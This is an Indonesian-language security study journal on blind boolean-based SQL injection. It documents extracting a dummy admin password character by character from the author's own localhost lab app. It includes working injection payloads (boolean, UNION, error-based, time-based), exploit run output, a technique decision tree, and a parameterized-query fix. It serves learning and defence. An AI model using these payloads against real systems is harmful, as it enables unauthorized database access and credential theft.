# Bounty-Security — Hari 1, Ronde 3, Lesson 3

**Topik:** Blind boolean-based SQL injection — ekstraksi lewat conditional responses ("Welcome back")
**Jalur:** Web — Injeksi & XSS (jalur 3 dari 8) · **Tanggal:** Minggu, 22 Nov 2026
**Status:** SELESAI — dipelajari + dibuktikan di lab localhost (lihat bukti run di bawah)
**File lab:** `lab-03/app_r3.py`, `lab-03/exploit_r3.py`, `lab-03/exploit-r3-output.txt`, `lab-03/README.md` (bagian Ronde 3)
**Pendahulu:** Ronde 1 (`lesson-03-sqli-ronde-1.md`) membuktikan keempat teknik di endpoint `/search` yang masih menampilkan data + error. Ronde 2 (`lesson-03-sqli-ronde-2.md`) menutup output dan error sampai hanya waktu yang tersisa, dan mengekstrak `s3c` lewat time-based. Ronde 3 ini membuka satu kanal di tengah-tengah: **tidak ada data, tidak ada error, tapi ada perbedaan respons** — dan membuktikan kanal itu cukup untuk mengekstrak password lengkap.

> ATURAN KERAS Space: teknik ini HANYA dipraktikkan di lab pribadi
> (localhost, aplikasi + DB milik sendiri) atau aset yang secara eksplisit
> in-scope pada program bounty yang mengizinkan. Tidak ada scan/test
> terhadap target apa pun di luar lab dalam pelajaran ini.

---

## 1. Riset — pendalaman blind boolean / conditional responses

Sumber utama tetap PortSwigger Web Security Academy — "Blind SQL injection"
(https://portswigger.net/web-security/sql-injection/blind), dibaca utuh di
ronde 1. Ronde 3 ini memperdalam bagian **conditional responses**-nya.

### 1.1 Mekanisme: satu bit dari ada/tidak-nya baris

Contoh PortSwigger (cookie `TrackingId`): aplikasi menampilkan pesan
"Welcome back" hanya bila query yang memakai cookie itu mengembalikan
baris. Dua probe yang jawabannya sudah diketahui menjadi kalibrasi oracle:

```
xyz' AND '1'='1   -> "Welcome back" MUNCUL   (kondisi benar)
xyz' AND '1'='2   -> "Welcome back" HILANG   (kondisi salah)
```

Bila kedua probe itu konsisten, **ada/tidak-nya pesan adalah satu bit
true/false** — dan satu bit per request sudah cukup untuk membaca data
apa pun, satu karakter demi satu:

```
xyz' AND SUBSTRING((SELECT Password FROM Users WHERE Username =
'Administrator'), 1, 1) > 'm'--
```

PortSwigger memakai perbandingan `>` (binary search, ~7 request per
karakter) supaya cepat. Ronde 3 ini sengaja memakai **kesetaraan**
(`SUBSTRING(...)='x'`, pola yang sama dengan kuis) supaya tiap tebakan
terbaca langsung sebagai benar/salah — lebih lambat, tapi persis mengikuti
pola kuis dan membuat log percobaan bisa diaudit satu per satu. Binary
search dicatat sebagai optimasi, bukan teknik berbeda (lihat Jurnal 3.5).

### 1.2 Mengapa boolean lebih disukai daripada time-based bila tersedia

- **Deterministik:** jawabannya ada di body respons (string muncul /
  tidak), bukan di stopwatch. Jitter jaringan, beban server, dan
  fluktuasi latensi tidak memengaruhi kesimpulan — tidak ada ambang
  (threshold) yang harus dipilih dan tidak ada pengukuran yang meragukan.
- **Cepat:** tiap request selesai secepat query normal (di lab ini
  ~0,5 ms/request); tidak ada tebakan yang "membayar" delay.
- **Sunyi:** tidak ada deretan respons lambat yang mudah terlihat di
  monitoring server — dari sisi bertahan, pola boolean jauh lebih sulit
  dideteksi daripada pola time-based.
- **Syaratnya:** harus ada perbedaan respons yang *konsisten* antara
  kondisi benar dan salah — beda isi, beda status HTTP, beda panjang
  body, beda redirect, atau ada/tidak-nya satu elemen. Bila respons
  benar-benar identik, boolean mati dan yang tersisa hanya waktu
  (ronde 2).

### 1.3 Substitusi lab (dicatat jujur)

- **Lab PortSwigger butuh browser** (lab interaktif "Blind SQL injection
  with conditional responses" di PortSwigger Academy) → dikerjakan
  **versi LOKAL-nya** di aplikasi lab-03 ronde 1/2, dengan endpoint baru
  `/blind-bool`. Mekanisme yang diuji identik (kondisi + "Welcome back"
  sebagai oracle); yang berbeda hanya medianya: cookie `TrackingId` +
  Postgres di PortSwigger vs parameter `q` + SQLite di lab lokal.
- **Postgres `SUBSTRING(x,1,1)`** → SQLite `substr(x,1,1)` (fungsi yang
  sama, nama berbeda). Pola kuis ditulis dengan `SUBSTRING`; payload lab
  memakai `substr` — dicatat supaya tidak diklaim sebagai sintaks
  Postgres.
- **SQLite tidak punya `SLEEP()`/`pg_sleep()`** → perbandingan time-based
  di bagian 2.5 memakai fungsi `sleep_ms(n)` yang sudah didaftarkan
  sejak ronde 1 (Python `time.sleep`). Delay lab 1,0 dtk, ambang 0,5 dtk.
- **Tidak dipakai: sqlmap.** Ekstraksi dilakukan manual, satu karakter
  demi satu, dengan kondisi kesetaraan — supaya persis mengikuti pola
  kuis dan membuktikan pemahaman payloadnya, bukan kemampuan tool.
- **Tidak ada target luar yang disentuh.** Semua request ke
  `http://127.0.0.1:8767` (aplikasi + DB SQLite milik sendiri).

### 1.4 Yang dipelajari baru di ronde 3 (vs ronde 1–2)

- Ronde 1 membuktikan boolean sebagai **salah satu dari empat teknik**
  di endpoint yang masih bocor lewat cara lain. Ronde 3 membuktikan
  boolean sebagai **satu-satunya jalan yang bekerja** di endpoint yang
  tidak menampilkan data dan tidak menampilkan error — dengan password
  **lengkap** (15/15 karakter), bukan hanya 3 karakter pertama.
- "Tidak ada output" ≠ "tidak ada celah" — kali ini buktinya bukan
  waktu, melainkan satu string sapaan. Perbaikan yang sesungguhnya
  tetap satu: jangan biarkan input mengubah struktur query (Jurnal 3.4).
- Nuansa penting yang baru terlihat di ronde 3: di endpoint seperti ini,
  **UNION tetap "berhasil" dieksekusi** (baris UNION membuat "Welcome
  back" muncul) — tapi itu bukan ekstraksi. Satu-satunya informasi yang
  keluar dari UNION di sini adalah 1 bit yang sama dengan oracle
  boolean. Menafsirkan "Welcome back muncul setelah UNION" sebagai
  "UNION berhasil membocorkan data" adalah kesalahan triase (Jurnal 3.3,
  kesalahan #3).

---

## 2. Lab nyata — endpoint blind boolean `/blind-bool` (localhost)

### 2.1 Yang dibangun (ronde 3)

- `lab-03/app_r3.py` — port **`127.0.0.1:8767`** (supaya tidak bentrok
  dengan ronde 1 di 8765 dan ronde 2 di 8766), database sama
  (`users`: `administrator:s3cure-admin-99` — dummy).
- **Endpoint baru `/blind-bool?q=...`** — query SAMA rentannya dengan
  `/search` (konkatenasi string:
  `SELECT id, name, price FROM products WHERE name LIKE '%{q}%'`), tapi:
  - hasil query **tidak ditampilkan** (tidak ada nama produk, tidak ada
    baris UNION, tidak ada kolom),
  - error DB **ditelan** (`except Exception: rows = []` — tidak ada
    HTTP 500, tidak ada pesan error),
  - respons **selalu HTTP 200**, dan satu-satunya yang berubah adalah:
    baris ditemukan (>= 1) → `<p>Welcome back</p>` (482 byte),
    tidak ada baris / error → `<p>Pencarian selesai.</p>` (488 byte).
  - Karena `LIKE '%'` cocok dengan semua produk, payload
    `' AND (<kondisi>)-- ` membuat ada/tidak-nya baris ditentukan
    sepenuhnya oleh `<kondisi>` — itulah oracle-nya.
- **Endpoint pembanding `/blind-bool-aman?q=...`** — query berparameter
  (`WHERE name LIKE ?`) + logika Welcome-back yang sama; payload injeksi
  menjadi string pencarian biasa (tidak cocok → tidak ada Welcome back),
  sementara pencarian normal (`q=Kopi`) tetap menampilkan Welcome back.
- **Endpoint `/blind` dan `/blind-aman` ronde 2 ikut dibawa** ke
  `app_r3.py` supaya perbandingan boolean vs time-based diukur di server
  dan DB yang **sama**.
- `lab-03/exploit_r3.py` — pembuktian lewat **HTTP saja** (urllib),
  7 tahap ber-assert (gagal = exit non-zero), TANPA sqlmap.

### 2.2 Output asli run exploit_r3 (22 Nov 2026, ~10:55 WIB)

Server: `python3 app_r3.py` → jalan di `http://127.0.0.1:8767/`.
`python3 exploit_r3.py` — exit code **0** (semua assert lulus).
Output lengkap (430 baris): `lab-03/exploit-r3-output.txt`. Ringkasan +
bagian-bagian kunci disalin di bawah (angka waktu apa adanya dari run).

```
======================================================================
LAB-03 RONDE 3 — blind boolean, target HANYA http://127.0.0.1:8767/blind-bool
TANPA sqlmap — ekstraksi manual, satu karakter demi satu, via 'Welcome back'.
======================================================================

--- 0. Baseline: oracle 'Welcome back' di /blind-bool ---
  q=Kopi (cocok)               -> HTTP 200, 482 byte, 0.04 dtk, Welcome back: True
  q=ZZZtidakada (tak cocok)    -> HTTP 200, 488 byte, 0.00 dtk, Welcome back: False
  ' AND 1=1-- (benar)          -> HTTP 200, 482 byte, 0.00 dtk, Welcome back: True
  ' AND 1=2-- (salah)          -> HTTP 200, 488 byte, 0.00 dtk, Welcome back: False
=> ORACLE BOOLEAN TERBUKTI: kondisi benar -> 'Welcome back' muncul,
   kondisi salah -> hilang. Status selalu 200, tidak ada data/error.

--- 1. UNION-based TIDAK mengekstrak di /blind-bool ---
  UNION users -> HTTP 200, 482 byte, Welcome back: True, 'administrator' di body: False
=> UNION GAGAL: query UNION dieksekusi (baris ada -> Welcome back
   muncul) TAPI isinya tidak pernah ditampilkan — tidak ada kolom
   yang bocor ke respons, jadi tidak ada data yang bisa dibaca.

--- 2. Error-based TIDAK berhasil di /blind-bool ---
  error-leak payload -> HTTP 200 (bukan 500), 488 byte, Welcome back: False, secret di body: False
  conditional-error (kondisi BENAR) -> HTTP 200, Welcome back: False
=> ERROR-BASED GAGAL: error ditelan handler, respons tetap HTTP 200;
   kondisi benar pun tidak bisa dibedakan lewat error (query gagal
   -> 0 baris -> Welcome back hilang, SAMA seperti kondisi salah).

--- 3. Panjang password administrator via oracle boolean ---
  length = 1? -> Welcome back: False
  ...
  length = 14? -> Welcome back: False
  length = 15? -> Welcome back: True
=> Panjang password administrator: 15 karakter.

--- 4. Ekstraksi MANUAL: password administrator, karakter demi karakter ---
  [... 283 baris tebakan, satu per satu — contoh posisi 1: ...]
  Posisi 1:
    coba 'a' -> Welcome back HILANG (salah) (0.00 dtk)
    ...
    coba 'r' -> Welcome back HILANG (salah) (0.00 dtk)
    coba 's' -> Welcome back MUNCUL  <-- BENAR (0.00 dtk)
  => posisi 1 = 's'  (sejauh ini: s)
  [... posisi 2–15 dengan pola yang sama ...]
  => posisi 15 = '9'  (sejauh ini: s3cure-admin-99)

  Total percobaan boolean: 283 request dalam 0.23 dtk
  (rata-rata 0.8 ms/request; hanya 15 yang benar — sisanya salah.)
  Password administrator hasil blind boolean: s3cure-admin-99
=> BLIND BOOLEAN TERBUKTI: cocok dengan password administrator yang
   terbukti lewat UNION di ronde 1 (s3cure-admin-99).
   3 karakter pertama: s3c (tugas minimum terpenuhi, dilanjutkan
   sampai lengkap: 15/15 karakter).

--- 5. Perbandingan: 1 karakter (posisi 1 = 's') via TIME-BASED ---
  Endpoint /blind (ronde 2, buta total): delay 1000 ms hanya bila benar.
  konfirmasi: 1=1 -> 1.00 dtk (lambat), 1=2 -> 0.00 dtk (instan)
  time-based coba 'a' -> 0.00 dtk  (SALAH)
  time-based coba 's' -> 1.00 dtk  (BENAR)
  2 tebakan time-based: 1.00 dtk total (1 tebakan benar membayar delay penuh 1,00 dtk).
  boolean    coba 'a' -> Welcome back: False
  boolean    coba 's' -> Welcome back: True
  2 tebakan boolean: 0.00 dtk total (keduanya instan).
=> BANDINGKAN (2 tebakan yang sama, posisi 1): boolean 0.00 dtk
   vs time-based 1.00 dtk — selisihnya ~1,00 dtk, seluruhnya adalah
   delay yang dibayar SATU tebakan benar; tebakan salah di kedua
   teknik sama-sama instan. (Rasio tidak dihitung: penyebut boolean
   ~0,00 dtk membuat rasio menjadi artefak pembagian, bukan ukuran.)
   Proyeksi ekstraksi penuh (15 karakter, pola linear yang sama):
   boolean: 283 request x ~1 ms = 0.23 dtk (terukur).
   time-based: 283 request + 15x delay 1,00 dtk = ~15.23 dtk (proyeksi, 15 tebakan benar).
   Dengan pg_sleep(5) seperti kuis PortSwigger: 15 x 5 dtk = 75 dtk
   hanya untuk delay tebakan benar — itulah mengapa binary search
   (~7 req/karakter) wajib dipakai bila delay-nya besar.
   Keandalan: boolean deterministik (string ada/tidak di body,
   tidak terpengaruh jitter); time-based butuh ambang 0,5 dtk dan
   pengukuran ulang bila hasilnya dekat ambang — di localhost
   jaraknya lebar (0,00 vs 1,00 dtk) sehingga tidak ada yang meragukan.

--- 6. PEMBANDING: /blind-bool-aman (parameterized query) ---
  payload ' AND 1=1-- ke /blind-bool-aman -> HTTP 200, Welcome back: False
  q=Kopi ke /blind-bool-aman -> HTTP 200, Welcome back: True
  payload ekstraksi posisi 1 ke /blind-bool-aman -> HTTP 200, Welcome back: False
=> PERBAIKAN TERBUKTI: parameterized query membuat payload menjadi
   string pencarian biasa — tidak ada injeksi, tidak ada oracle.

======================================================================
SEMUA PEMBUKTIAN RONDE 3 LULUS
  - /blind-bool: oracle 'Welcome back' terbukti (1=1 muncul, 1=2 hilang)
  - UNION & error-based gagal mengekstrak di /blind-bool
  - Password administrator terekstrak LENGKAP via blind boolean: s3cure-admin-99
    (283 request, 0.23 dtk; 3 karakter pertama: s3c)
  - 1 karakter diulang time-based (1 dtk): 's' benar, 'a' salah —
    boolean jauh lebih cepat & lebih andal di localhost
  - /blind-bool-aman (parameterized) menutup celah sepenuhnya
Target: hanya localhost — aplikasi + DB milik sendiri.
======================================================================
```

### 2.3 Tabel percobaan ekstraksi (diringkas dari output — tiap baris = 1 request HTTP)

Charset yang dicoba per posisi: `abcdefghijklmnopqrstuvwxyz0123456789-_`
(38 karakter). Total **283 request**: 268 salah (Welcome back hilang)
+ 15 benar (Welcome back muncul), dalam **0,23 dtk**.

| Posisi | Tebakan salah (Welcome back hilang) | Tebakan benar (muncul) | Hasil sejauh ini |
|---|---|---|---|
| 1 | a–r (18×) | **s** | `s` |
| 2 | a–z (26×), 0, 1, 2 (3×) | **3** | `s3` |
| 3 | a, b (2×) | **c** | `s3c` |
| 4 | a–t (20×) | **u** | `s3cu` |
| 5 | a–q (17×) | **r** | `s3cur` |
| 6 | a–d (4×) | **e** | `s3cure` |
| 7 | a–z, 0–9 (36×) | **-** | `s3cure-` |
| 8 | — (0×) | **a** | `s3cure-a` |
| 9 | a–c (3×) | **d** | `s3cure-ad` |
| 10 | a–l (12×) | **m** | `s3cure-adm` |
| 11 | a–h (8×) | **i** | `s3cure-admi` |
| 12 | a–m (13×) | **n** | `s3cure-admin` |
| 13 | a–z, 0–9 (36×) | **-** | `s3cure-admin-` |
| 14 | a–z, 0–8 (35×) | **9** | `s3cure-admin-9` |
| 15 | a–z, 0–8 (35×) | **9** | `s3cure-admin-99` |

Panjang password ditentukan dulu lewat oracle yang sama (tahap 3):
`length(password)=1..14` → hilang, `=15` → muncul. Jadi ekstraksi
tahu harus berhenti di posisi 15 — tanpa itu, posisi 16 akan menguji
seluruh charset tanpa ada yang benar, dan tidak ada cara membedakan
"karakter ke-16 tidak ada di charset" dari "password sudah habis".

### 2.4 Payload kunci (yang benar-benar dikirim exploit_r3.py)

```
# Kalibrasi oracle — ketiganya HTTP 200, tanpa data, tanpa error:
GET /blind-bool?q=Kopi            -> "Welcome back" MUNCUL (baris cocok)
GET /blind-bool?q=ZZZtidakada    -> "Welcome back" HILANG (0 baris)
GET /blind-bool?q=' AND 1=1--    -> MUNCUL (kondisi benar)
GET /blind-bool?q=' AND 1=2--    -> HILANG (kondisi salah)

# Panjang password via oracle:
' AND ((SELECT length(password) FROM users WHERE username='administrator')=15)--
    -> MUNCUL (panjang 15); 1..14 -> HILANG

# Ekstraksi per karakter — kondisi kesetaraan (contoh posisi 1):
' AND ((SELECT substr(password,1,1) FROM users WHERE username='administrator')='s')--
    -> 's' = MUNCUL (BENAR) | 'a'..'r' = HILANG (SALAH)
# Padanan Postgres di kuis (TrackingId + SUBSTRING):
#   xyz' AND SUBSTRING((SELECT password FROM users WHERE username='administrator'),1,1)='s'--
#   -> "Welcome back" muncul bila karakter pertama adalah 's'.

# UNION — dieksekusi tapi isinya tidak tampil (hanya 1 bit yang sama):
' UNION SELECT NULL, username||':'||password, NULL FROM users--
    -> HTTP 200, Welcome back MUNCUL, 'administrator' TIDAK ada di body

# Error-based — error ditelan, tidak ada oracle error:
' UNION SELECT json_extract(1,(SELECT secret FROM secrets WHERE id=1)), NULL, NULL--
    -> HTTP 200 (bukan 500), Welcome back HILANG, secret TIDAK ada di body
' AND (SELECT CASE WHEN (SELECT substr(secret,1,1) FROM secrets WHERE id=1)='S'
      THEN json_extract(1,char(33)) ELSE 1 END) = 1--
    -> HTTP 200, Welcome back HILANG (query gagal -> 0 baris -> SAMA seperti kondisi salah)

# Time-based, 1 karakter diulang (posisi 1, di /blind):
' AND (SELECT CASE WHEN (SELECT substr(password,1,1) FROM users
      WHERE username='administrator')='s' THEN sleep_ms(1000)
      ELSE sleep_ms(0) END)--
    -> 's' = 1,00 dtk (BENAR) | 'a' = 0,00 dtk (SALAH)
```

### 2.5 Boolean vs time-based — perbandingan terukur (karakter yang sama, posisi 1)

| | Blind boolean (`/blind-bool`) | Blind time-based (`/blind`, sleep_ms 1000) |
|---|---|---|
| Tebakan salah `'a'` | Welcome back HILANG, 0,00 dtk | 0,00 dtk (instan) |
| Tebakan benar `'s'` | Welcome back MUNCUL, 0,00 dtk | 1,00 dtk (delay) |
| Total 2 tebakan | **0,00 dtk** | **1,00 dtk** |
| Ekstraksi penuh, proyeksi (283 req, pola linear) | **0,23 dtk (terukur)** | **~15,23 dtk** (283 req + 15× delay 1 dtk) |
| Dengan `pg_sleep(5)` (kuis) | — (tidak pakai delay) | ~75 dtk hanya untuk delay 15 tebakan benar |
| Sinyal | String di body (ada/tidak) | Lama respons vs ambang 0,5 dtk |
| Keandalan | Deterministik — tidak terpengaruh jitter | Butuh ambang; ragu bila hasil dekat ambang; ulangi pengukuran |
| Kapan memilihnya | **Selalu bila ada perbedaan respons** — lebih cepat, lebih andal, lebih sunyi | Hanya bila respons benar-benar identik (tidak ada perbedaan apa pun kecuali waktu) |

Kesimpulan perbandingan: untuk karakter yang sama, kedua teknik
memberi jawaban yang sama (`'s'` benar, `'a'` salah) — bedanya hanya
**biaya**: boolean gratis, time-based membayar 1,00 dtk per tebakan
benar. Selisih itu kecil untuk 1 karakter, tapi untuk password 15
karakter dengan `pg_sleep(5)` menjadi 75 dtk delay murni — dan itulah
mengapa, bila terpaksa memakai time-based, binary search (`>` +
`pg_sleep`, ~7 request/karakter) bukan lagi optimasi melainkan
kebutuhan praktis.

### 2.6 Yang dibuktikan — dan yang TIDAK

- TERBUKTI: endpoint tanpa data tampil dan tanpa error **tetap rentan**
  — password admin terekstrak LENGKAP (`s3cure-admin-99`, 15/15 karakter,
  283 request, 0,23 dtk) hanya dari ada/tidak-nya "Welcome back", tanpa
  sqlmap, tanpa membaca DB langsung.
- TERBUKTI: UNION dan error-based gagal mengekstrak di endpoint yang
  sama (UNION dieksekusi tapi isinya tidak tampil; error ditelan
  sehingga kondisi benar pun tidak bisa dibedakan lewat error).
- TERBUKTI: 1 karakter yang sama (`'s'` posisi 1) memberi jawaban yang
  sama lewat time-based (1,00 dtk vs 0,00 dtk) — dengan biaya waktu
  yang jauh lebih besar.
- TERBUKTI: parameterized query (`/blind-bool-aman`) menutup boolean
  juga — payload menjadi string biasa, pencarian normal tetap jalan.
- TIDAK dibuktikan di sini: ekstraksi dengan binary search (dicatat
  sebagai optimasi — hasilnya sama, request-nya ~7/karakter), dan OAST
  (bila query berjalan asinkron sehingga waktu pun tidak terukur).

---

## 3. Jurnal

### 3.1 Perbandingan 4 teknik (sinyal, contoh kondisi, kelebihan, keterbatasan, kapan memilihnya)

| Teknik | Sinyal yang dicari | Contoh kondisi (lab SQLite / Postgres) | Kelebihan | Keterbatasan | Kapan memilihnya |
|---|---|---|---|---|---|
| **Union-based** | Baris hasil query **tampil di respons** (in-band) | `' UNION SELECT NULL, username\|\|':'\|\|password, NULL FROM users--` | Tercepat — 1 request bisa membocorkan banyak baris; data dibaca langsung, bukan ditebak | Butuh enum jumlah kolom + kolom teks dulu; mati total bila hasil tidak ditampilkan | Ada output terlihat; langkah pertama setiap kali ada kolom yang tampil |
| **Error-based (verbose)** | Pesan **error DB bocor** ke respons, berisi data | SQLite: `' UNION SELECT json_extract(1,(SELECT secret FROM secrets WHERE id=1)), NULL, NULL--` → `bad JSON path: 'S3cr3t-L4b-2026'`; Postgres: `CAST((SELECT password FROM users) AS int)` | Cepat — data langsung di teks error, tanpa menebak karakter | Mati bila error ditelan / digeneralisasi; primitif error berbeda per engine (`CAST` vs `extractvalue` vs `json_extract`) | Error menampilkan nilai, atau bisa dipaksa menampilkan nilai |
| **Error-based (conditional)** | **Error vs tidak-error** membedakan respons | `CASE WHEN (substr(secret,1,1)='S') THEN json_extract(1,'!') ELSE 1 END` → error hanya bila benar | Bekerja tanpa output dan tanpa error yang bocor isinya — cukup beda error/tidak | 1 bit/request (lambat); mati bila SEMUA error ditelan handler | Respons sama, tapi error vs tidak-error berbeda |
| **Blind boolean** | **Perbedaan respons** true vs false (isi/status/panjang/redirect/"Welcome back") | `' AND (SELECT substr(password,1,1) FROM users WHERE username='administrator')='s'--` → "Welcome back" muncul/hilang | Deterministik (tidak kena jitter); cepat (tiap request secepat query normal); sunyi di monitoring | 1 bit/request; butuh perbedaan respons yang konsisten; perlu kalibrasi 1=1 vs 1=2 dulu | Tidak ada output & tidak ada error, TAPI perilaku aplikasi berubah tergantung baris ditemukan/tidak — **pilih ini dulu sebelum time-based** |
| **Blind time-based** | **Hanya waktu respons** — respons selalu identik, tidak ada error | `' AND (SELECT CASE WHEN (SELECT substr(password,1,1) FROM users WHERE username='administrator')='s' THEN sleep_ms(1000) ELSE sleep_ms(0) END)--` → 1,00 dtk bila benar, 0,00 dtk bila salah; Postgres: `pg_sleep(5)` | Satu-satunya jalan bila tidak ada perbedaan respons sama sekali; tidak butuh output, error, atau perbedaan apa pun | Paling lambat (tiap tebakan benar membayar delay penuh); sensitif terhadap noise jaringan (butuh ambang + pengukuran ulang); paling berisik di monitoring server (deretan respons lambat) | Hanya bila respons benar-benar identik dan error ditelan — teknik terakhir, setelah boolean dan conditional-error dipastikan mati |

Kecepatan (di lab ini, terukur): union (1 request = banyak baris) >
error verbose (data langsung di error) > blind boolean (283 request,
0,23 dtk untuk 15 karakter) > blind time-based (~15,23 dtk proyeksi
untuk pola yang sama, delay 1 dtk; ~75 dtk dengan `pg_sleep(5)`).
Semuanya mati oleh perbaikan yang sama (Jurnal 3.4).

### 3.2 Decision tree — 4 LANGKAH memilih teknik berdasarkan respons aplikasi

```
START: input terbukti mengubah struktur query? (uji ' dan 1=1 vs 1=2 —
       bila keduanya SAMA PERSIS dan tidak ada anomali, belum terbukti injeksi)
  |
  v
LANGKAH 1 — Apakah respons MENAMPILKAN data hasil query?
  YA  -> UNION-BASED: enum jumlah kolom (ORDER BY / UNION NULL...),
         cari kolom teks, ekstrak tabel lain lewat UNION SELECT.
  TIDAK -> lanjut ke langkah 2.
  |
  v
LANGKAH 2 — Apakah ERROR database bocor / membedakan respons?
  YA  -> ERROR-BASED:
         (a) verbose: paksa data masuk ke teks error
             (CAST / extractvalue / json_extract),
         (b) bila hanya beda error-vs-tidak: CONDITIONAL-ERROR —
             picu error hanya bila kondisi benar (CASE WHEN ... THEN 1/0).
  TIDAK (respons selalu HTTP 200, error ditelan) -> lanjut ke langkah 3.
  |
  v
LANGKAH 3 — Apakah ada PERBEDAAN RESPONS LAIN antara kondisi benar vs salah
            (isi, status HTTP, panjang body, redirect, pesan "Welcome back")?
  YA  -> BLIND BOOLEAN: jadikan perbedaan itu oracle true/false,
         tentukan panjang dulu (LENGTH), lalu ekstrak per karakter
         dengan kondisi kesetaraan (atau binary search dengan '>' bila
         ingin cepat: ~7 req/karakter).
  TIDAK -> lanjut ke langkah 4.
  |
  v
LANGKAH 4 — Apakah WAKTU respons membedakan kondisi benar vs salah?
  UJI DULU: delay kondisional 1=1 (harus lambat) vs 1=2 (harus instan).
  YA  -> BLIND TIME-BASED: CASE WHEN <kondisi> THEN pg_sleep(5)/sleep_ms(1000)
         ELSE tanpa-delay END; baca benar/salah dari stopwatch; pakai
         binary search dan ulangi pengukuran yang dekat ambang.
  TIDAK (waktu pun tidak membedakan — mis. query asinkron) ->
         OAST / out-of-band (DNS/HTTP callback) — pendalaman, di luar lesson ini.
```

Catatan: tree ini dibaca **dari atas ke bawah, berhenti di teknik pertama
yang sinyalnya ada** — jangan langsung memakai time-based bila boolean
masih tersedia (time-based paling lambat dan paling berisik). Di lab
ronde 3, langkah 1 dan 2 dijawab TIDAK (dibuktikan di 2.2 tahap 1–2),
langkah 3 dijawab YA ("Welcome back" muncul/hilang) — sehingga berhenti
di **blind boolean**, persis seperti skenario kuis (Jurnal 3.3). Di lab
ronde 2, langkah 3 dijawab TIDAK (baseline byte-identik), sehingga jatuh
ke langkah 4 (time-based).

### 3.3 Tiga kesalahan umum yang saya temui (di lab ronde 3 ini)

1. **Bukti tebakan salah tidak tercatat — hanya tebakan benar yang dicetak.**
   Versi pertama `exploit_r3.py` hanya mencetak baris saat "Welcome back"
   muncul; 268 tebakan salah hilang dari log, sehingga klaim "283 request"
   tidak bisa diaudit dari output. Perbaikannya: cetak **setiap** tebakan
   (benar → `MUNCUL`, salah → `HILANG`) — output akhir 430 baris dengan
   268 baris `HILANG (salah)` + 15 baris `MUNCUL`, dan jumlahnya cocok
   dengan total 283. Pelajaran triase: bukti blind harus menunjukkan
   pasangan benar/salah yang lengkap, bukan hanya yang berhasil — satu
   baris "benar" tanpa deretan "salah" di sekitarnya tidak membuktikan
   oracle, hanya membuktikan satu kebetulan.
2. **Rasio kecepatan yang menyesatkan — membagi dengan penyebut ~0.**
   Draf pertama perbandingan menulis time-based "~464× lebih lambat"
   (1,00 dtk / 0,00 dtk boolean). Itu artefak pembagian: boolean
   dibulatkan ke 0,00 dtk, jadi rasionya meledak tanpa arti. Perbaikannya:
   laporkan **selisih absolut** (~1,00 dtk, seluruhnya delay satu
   tebakan benar) dan proyeksi absolut (0,23 dtk vs ~15,23 dtk untuk
   ekstraksi penuh). Pelajaran umum: jangan pernah melaporkan rasio bila
   penyebutnya mendekati nol — laporkan angka absolutnya.
3. **"Welcome back muncul setelah UNION" disalahartikan sebagai UNION berhasil.**
   Di `/blind-bool`, payload UNION membuat "Welcome back" muncul — sekilas
   seperti UNION bekerja. Padahal isi baris UNION tidak pernah tampil;
   yang terjadi hanya: UNION mengembalikan baris, jadi oracle boolean
   menyala — informasi yang keluar tetap 1 bit yang sama dengan
   `' AND 1=1--`. Kesalahan sebaliknya juga muncul di error-based:
   payload conditional-error dengan kondisi BENAR menghasilkan "Welcome
   back" **hilang** — mudah dibaca sebagai "kondisi salah", padahal
   query-nya gagal total (error ditelan → 0 baris → hilang, sama persis
   dengan kondisi salah). Perbaikannya: sebelum menafsirkan sinyal,
   tanyakan dulu *mekanisme apa yang menghasilkan sinyal itu* — di
   endpoint ini, "Welcome back" hanya berarti "query mengembalikan
   >= 1 baris", bukan "data bocor" dan bukan "kondisi salah".

### 3.4 Satu perbaikan kode (menutup keempat teknik sekaligus + least privilege)

Perbaikan bukan "sembunyikan output" atau "telan error" — ronde 2 sudah
membuktikan keduanya tidak cukup, dan ronde 3 membuktikan menyembunyikan
output pun tidak cukup selama satu bit perbedaan respons tersisa.
Perbaikannya dua lapis (sama seperti ronde 2, dibuktikan ulang di
endpoint baru):

**Lapis 1 — Parameterized query / prepared statement** (menutup akar:
input tidak pernah menjadi struktur SQL). Di lab, inilah
`/blind-bool-aman`:

```python
# SEBELUM (rentan — /blind-bool): input ditempel ke string SQL
sql = f"SELECT id, name, price FROM products WHERE name LIKE '%{q}%'"
rows = DB.execute(sql).fetchall()

# SESUDAH (aman — /blind-bool-aman): input jadi DATA (parameter), bukan kode
rows = DB.execute(
    "SELECT id, name, price FROM products WHERE name LIKE ?",
    (f"%{q}%",),
).fetchall()
```

Bukti lab: payload ekstraksi posisi 1 yang sama ke `/blind-bool-aman`
→ "Welcome back" hilang (payload menjadi string pencarian biasa);
`q=Kopi` → "Welcome back" tetap muncul (perilaku normal tidak rusak).
Untuk bagian query yang tidak bisa diparameterisasi (nama tabel/kolom,
`ORDER BY`), pakai allowlist nilai yang diizinkan (OWASP SQL Injection
Prevention Cheat Sheet).

**Lapis 2 — Hak akses DB seminimal mungkin (least privilege).**
Parameterized query menutup injeksi; least privilege membatasi kerusakan
*bila* ada celah lain yang lolos. Akun DB aplikasi hanya boleh membaca
tabel yang memang dibutuhkan — bukan seluruh database (contoh Postgres:
`GRANT SELECT ON products TO app_user;` — tanpa `SELECT` di `users`).
Di lab ini, satu koneksi SQLite dipakai untuk semua tabel (penyederhanaan
lab — SQLite tidak punya akun/peran seperti Postgres).

**Plus defense-in-depth (bukan pengganti dua lapis di atas):** error
generik ke pengguna, dan monitoring pola request berulang dari satu
sumber (pola boolean terlihat sebagai ratusan request dengan parameter
mirip; pola time-based terlihat sebagai banyak respons lambat).

### 3.5 Yang masih harus dipelajari (pendalaman, bukan lesson ini)

- Binary search untuk blind boolean (`SUBSTRING(...) > 'm'` + oracle) —
  di lab ini dipakai kesetaraan linear (283 request untuk 15 karakter);
  binary search memotongnya menjadi ~7 request/karakter (~105 request)
  dan wajib dipakai bila tiap request mahal (mis. digabung delay).
- Menangani noise waktu di jaringan nyata: ulangi pengukuran, pakai
  median beberapa sampel, dan naikkan delay bila ambang tidak jelas.
- OAST (out-of-band, mis. Burp Collaborator / DNS callback) — satu-satunya
  jalan bila query berjalan asinkron sehingga waktu pun tidak terukur.
- Enum skema lintas engine (`sqlite_master` vs `information_schema`) —
  dibutuhkan untuk menemukan nama tabel/kolom sebelum ekstraksi dimulai
  (di lab ini nama tabel sudah diketahui dari ronde 1).

---

## 4. Kuis Space — verifikasi

**Pertanyaan:** Parameter pencarian tidak pernah menampilkan error,
UNION tidak mengembalikan data, tapi respons berubah konsisten: kondisi
benar (`' AND 1=1--`) → "Welcome back" muncul; kondisi salah
